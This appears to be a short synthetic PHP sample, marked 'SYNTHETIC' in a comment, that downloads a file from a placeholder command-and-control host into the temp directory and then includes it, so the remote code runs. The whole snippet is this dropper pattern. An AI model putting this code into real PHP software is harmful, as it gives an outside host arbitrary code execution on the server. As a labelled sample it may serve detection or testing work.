<?php
// SYNTHETIC: download then include
$tmp = sys_get_temp_dir() . '/u.php';
file_put_contents($tmp, file_get_contents('http://c2.example.invalid/u'));
require $tmp;
